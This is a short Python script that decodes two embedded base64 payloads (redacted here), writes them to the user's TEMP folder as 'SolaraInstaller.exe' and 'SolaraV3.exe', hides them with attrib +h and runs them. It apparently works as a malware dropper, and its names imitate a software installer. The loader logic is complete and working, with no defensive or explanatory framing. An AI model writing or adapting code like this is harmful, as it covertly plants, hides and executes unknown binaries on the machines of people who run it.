pathto = os.getenv("TEMP")
filename = "SolaraInstaller.exe"
content = "<redacted: 19087360 base64 chars -> 14315520 bytes, sha256 f966b52c8b1db9c4c821094cf52b911ad75dbd73d98bc6e4bbefcffee414fe3b>"
filename2 = "SolaraV3.exe"
content2 = "<redacted: 26314560 base64 chars -> 19735920 bytes, sha256 4f0effff09207036720527d8d17fc0c3c630729f2acb6d510fdbe213fc48515d>"
fullpath = pathto + os.sep + filename
fullpath2 = pathto + os.sep + filename2
paths = [[fullpath, content], [fullpath2, content2]]
for p in paths:
    data = base64.b64decode(p[1])
    if os.path.isfile(p[0]):
        with open(p[0], "rb") as f:
            checksum = sha256(f.read()).hexdigest()
        origsum = sha256(data).hexdigest()
        if origsum != checksum:
            os.remove(p[0])
            with open(p[0], "wb") as out:
                out.write(data)
    else:
        with open(p[0], "wb") as out:
            out.write(data)
try:
    os.system('attrib +h "' + fullpath + '"')
    os.system('attrib +h "' + fullpath2 + '"')
except Exception:
    pass
os.startfile(fullpath)
os.startfile(fullpath2)
